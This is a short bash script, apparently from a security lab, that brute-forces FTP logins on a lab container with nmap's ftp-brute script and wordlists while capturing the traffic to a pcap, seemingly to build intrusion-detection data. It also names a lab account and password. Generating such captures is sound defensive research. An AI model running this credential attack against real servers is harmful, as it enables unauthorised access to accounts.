#!/usr/bin/env bash
# FTP-Patator: credential-stuffing brute force against vsftpd on server-b (files.corp.lab,
# 10.10.10.11), using nmap's ftp-brute NSE script with the same lab-only user/password list
# as ssh_patator.sh (labuser/Pass123 is the real account), from the attacker container,
# captured on r1's servers-facing interface.
# Isolated lab only: internal networks, the lab's own container as the target, bounded run
# (fixed user/pass lists, --script-timeout caps the worst case).
# Usage: lab/attacks/ftp_patator.sh <prefix> -> writes lab/captures/<prefix>_ftp_patator.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
victim=10.10.10.11
init_capture
pick_attacker

echo "== FTP-Patator: ftp-brute over $(wc -l < attacks/wordlists/users.txt) users x $(wc -l < attacks/wordlists/passwords.txt) passwords =="
start_capture "${prefix}_ftp_patator"
$compose exec -T "$attacker" nmap -p21 --script ftp-brute \
  --script-args "userdb=/wordlists/users.txt,passdb=/wordlists/passwords.txt,ftp-brute.timeout=4s" \
  --script-timeout 180s "$victim" || true
stop_capture "${prefix}_ftp_patator"

echo "done: lab/captures/${prefix}_ftp_patator.pcap"